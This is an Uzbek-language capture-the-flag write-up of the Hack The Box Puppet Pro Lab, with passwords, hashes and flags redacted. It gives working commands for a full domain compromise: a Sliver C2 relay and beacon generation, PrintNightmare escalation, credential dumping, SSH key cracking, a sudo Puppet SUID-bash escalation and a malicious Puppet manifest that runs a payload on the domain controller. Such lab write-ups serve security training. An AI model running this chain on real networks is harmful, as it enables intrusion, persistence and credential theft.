# HTB Puppet Pro Lab — Yechim (Write-up)

**Muallif:** cyber13
**Platforma:** Hack The Box
**Qiyinlik darajasi:** Pro / Advanced
**Yo'nalish:** Active Directory | Windows | Linux | Sliver C2 | Privilege Escalation

> Ushbu repository HTB Puppet Pro Lab bo'yicha o'tkazilgan ruxsat etilgan (authorized) tekshiruvni hujjatlashtiradi. Maxfiy ma'lumotlar — parollar, hashlar va to'liq flag qiymatlari — qasddan yashirilgan (redacted).

## Mundarija

- Umumiy ma'lumot
- Lab arxitekturasi
- Hujum zanjiri
  1. Boshlang'ich kirish — Sleep
  2. Windows huquqlarini oshirish — Nightmare
  3. Lateral Movement — Dance
  4. Domain Controller'ni egallash — Puppet Master
- Vositalar
- Asosiy xulosalar
- Ogohlantirish

## Umumiy ma'lumot

Puppet — bir nechta bosqichdan iborat Active Directory lab bo'lib, unda Windows tizimlari, Linux asosidagi Puppet Master, service-account'dan noto'g'ri foydalanish va configuration-management xavfsizligi masalalari qatnashadi.

Bu tekshiruv bir nechta xavfsizlik zaifliklarini zanjir shaklida birlashtirib, butun domainni qanday egallash mumkinligini ko'rsatadi.

## Lab arxitekturasi

| Host | IP manzil | Operatsion tizim | Roli |
|---|---|---|---|
| File01 | 172.16.40.50 | Windows | Fayl server |
| Puppet | 172.16.40.200 | Ubuntu | Puppet Master |
| DC01 | 172.16.40.5 | Windows | Domain Controller |
| Gateway | 10.13.38.33 | — | Tashqi kirish |

## Hujum zanjiri

```
Anonymous FTP
     |
     v
Exposed Sliver Configuration
     |
     v
Sliver C2 Connection
     |
     v
File01 — Bruce Smith
     |
     v
PrintNightmare
     |
     v
Local Administrator / SYSTEM
     |
     v
Credential Extraction
     |
     v
svc_puppet_win_t1
     |
     v
Puppet Service Process
     |
     v
DC01 IT Share
     |
     v
SSH Private Key Recovery
     |
     v
Puppet Server — SSH Access
     |
     v
Puppet Sudo Misconfiguration
     |
     v
Linux Root
     |
     v
Malicious Puppet Manifest
     |
     v
DC01 — SYSTEM Context
     |
     v
SYSTEM DPAPI Credential Recovery
```

### 1. Boshlang'ich kirish — Sleep

#### Anonymous FTP

Birinchi topilma — anonim ravishda kirish mumkin bo'lgan FTP xizmati edi.

```
ftp 10.13.38.33
```

Topilgan fayllar:

```
red_127.0.0.1.cfg
sliver-client_linux
```

Yuklab olish:

```
ftp> mget red_127.0.0.1.cfg sliver-client_linux
```

#### C2 Port Forwarding

Konfiguratsiya faylida localhost'ga bog'langan Sliver endpoint ko'rsatilgan edi.

TCP relay o'rnatildi:

```
sudo socat TCP-LISTEN:31337,reuseaddr,fork TCP:10.13.38.33:31337
```

Sliver klienti ishga tushirildi va mavjud beacon'ga ulanildi:

```
./sliver-client_linux
beacons
use <BEACON_ID>
interactive
sessions
use <SESSION_ID>
```

**Natija:** File01 serveriga `PUPPET\bruce.smith` nomidan boshlang'ich kirish amalga oshirildi.

### 2. Windows huquqlarini oshirish — Nightmare

#### Enumeratsiya

Puppet bilan bog'liq fayllar aniqlandi:

```
C:\ProgramData\Puppet\
    puppet-update.exe
    puppet.ps1
```

Point and Print registry sozlamalari tekshirildi:

```
Get-ItemProperty -Path `
'HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint'
```

Muhim qiymatlar:

```
NoWarningNoElevationOnInstall              : 1
RestrictDriverInstallationToAdministrators : 0
```

#### PrintNightmare

Zaif printer konfiguratsiyasi huquqlarni oshirish imkonini berdi.

Tegishli zaiflik:

- CVE-2021-1675 / CVE-2021-34527
- Print Spooler
- Point and Print siyosatidagi noto'g'ri sozlama

Lokal administrator huquqlarini olish uchun **Invoke-Nightmare** implementatsiyasidan foydalanildi.

Natijadagi akkaunt quyidagicha tekshirildi:

```
net localgroup Administrators
```

Keyinchalik SYSTEM darajasidagi kontekst o'rnatildi.

#### Credential Extraction

Tegishli registry hive'lari yig'ildi:

```
SAM
SECURITY
SYSTEM
```

Offline tahlil Impacket yordamida amalga oshirildi:

```
impacket-secretsdump \
  -sam sam.save \
  -security sec.save \
  -system sys.save \
  LOCAL
```

Olingan ma'lumotlar orasida LSA secrets va service-account ma'lumotlari bor edi.

**Natija:** `svc_puppet_win_t1` akkaunti aniqlandi.

### 3. Lateral Movement — Dance

#### Puppet Service Enumeration

Puppet xizmati konfiguratsiyasi tekshirildi:

```
sc.exe qc puppet
```

Xizmat quyidagi akkaunt ostida ishlar edi:

```
svc_puppet_win_t1@puppet.vl
```

Beacon tegishli service jarayoniga migratsiya qilindi:

```
migrate -p <PUPPET_SERVICE_PID>
```

#### Domain Share Enumeration

Ichki IT share'ga kirish mumkin edi:

```
\\dc01.puppet.vl\it
```

`.ssh` papkasida quyidagilar topildi:

```
ed25519
ed25519.pub
```

Private key offline tahlil uchun yuklab olindi.

#### SSH Key Passphrase Recovery

```
ssh2john ed25519 > ed25519.hash

john ed25519.hash \
  --wordlist=/usr/share/wordlists/rockyou.txt
```

#### Puppet serveriga SSH orqali kirish

Sliver orqali SSH port forward o'rnatildi:

```
portfwd add --bind 2222 -r 172.16.40.200:22
```

Ulanish:

```
ssh -i ed25519 \
  -p 2222 \
  'svc_puppet_lin_t1@puppet.vl'@127.0.0.1
```

#### Linux huquqlarini oshirish

Sudo enumeratsiyasi:

```
sudo -l
```

Aniqlangan ruxsat:

```
(ALL) NOPASSWD: /usr/bin/puppet
```

Puppet'dan Bash'ning SUID bitini o'zgartirish uchun foydalanildi:

```
sudo puppet apply -e \
"exec { '/bin/sh -c \"chmod u+s /bin/bash\"': }"

bash -p
```

Tekshirish:

```
id
```

**Natija:** Puppet serverida root huquqlari qo'lga kiritildi.

### 4. Domain Controller'ni egallash — Puppet Master

#### Puppet Manifest'ni o'zgartirish

Production manifest katalogi tayyorlandi:

```
mkdir -p /etc/puppet/code/environments/production/manifests
```

DC01'ga mo'ljallangan node-specific manifest:

```
node 'dc01.puppet.vl' {
  exec { 'pwned':
    command   => 'C:\\Windows\\System32\\cmd.exe /c \\\\file01.puppet.vl\\files\\update.exe',
    logoutput => true,
  }
}

node default {
  notify { 'This is the default node': }
}
```

#### Payload tayyorlash

Ichki C2 endpoint uchun Windows x64 Sliver beacon generatsiya qilindi:

```
generate beacon --mtls <PUPPET_SERVER_IP>:8443 \
  --os windows --arch amd64 --save /tmp/update.exe
```

Executable fayl File01 tarmoq share'iga joylashtirildi:

```
\\file01.puppet.vl\files\update.exe
```

#### Domain Controller'da bajarilish

Puppet agent yangilangan catalog'ni qayta ishlaganda, ko'rsatilgan dastur bajarildi.

DC01'dan yangi beacon paydo bo'ldi.

**Natija:** Domain Controller'ning Puppet service kontekstida muvaffaqiyatli bajarilish amalga oshirildi.

#### SYSTEM DPAPI tahlili

Machine darajasidagi credential triage uchun SharpDPAPI ishlatildi:

```
SharpDPAPI.exe machinetriage
```

Tahlil natijasida quyidagi akkaunt bilan bog'liq SYSTEM-himoyalangan Task Scheduler credential aniqlandi:

```
PUPPET\root
```

Bu yakuniy maqsadni yakunladi.

**Yakuniy flag:** Yashirilgan (Redacted).

## Vositalar

| Vosita | Maqsadi |
|---|---|
| FTP | Anonim FTP enumeratsiyasi |
| socat | TCP forwarding |
| Sliver | C2 va session boshqaruvi |
| PowerShell | Windows enumeratsiyasi |
| PrintNightmare | Windows huquqlarini oshirish |
| Impacket | Offline credential tahlili |
| John the Ripper | SSH key passphrase recovery |
| SSH | Linux masofaviy kirish |
| Puppet | Configuration management va huquqlarni oshirish |
| SharpDPAPI | DPAPI credential tahlili |

## Asosiy xulosalar

- Anonim FTP ichki C2 konfiguratsiyasini oshkor qildi.
- File01'da ekspluatatsiya qilish mumkin bo'lgan Print Spooler konfiguratsiyasi mavjud edi.
- Lokal huquqlarni oshirish service-account credential'larini ochib berdi.
- Puppet service akkaunti domainning muhim resurslariga kira olardi.
- SSH private key ichki tarmoq share'i orqali kirish mumkin bo'lgan holatda qoldirilgan edi.
- Puppet'ga cheklanmagan sudo ruxsati Linux'da root huquqlarini olish imkonini berdi.
- Puppet Master'ni egallash Domain Controller'da kod bajarishga olib keldi.
- SYSTEM darajasidagi DPAPI tahlili himoyalangan credential'larni oshkor qildi.

## Ogohlantirish

Ushbu yechim ruxsat etilgan Hack The Box lab muhitiga asoslangan bo'lib, faqat ta'lim va kiberxavfsizlik tadqiqotlari maqsadida mo'ljallangan.

Parollar, hashlar va to'liq flag qiymatlari yashirilgan.

**Muallif:** cyber13
**Mavzular:** Active Directory, Red Team, Windows Security, Linux Security, Lateral Movement, Privilege Escalation, Puppet, Sliver C2.
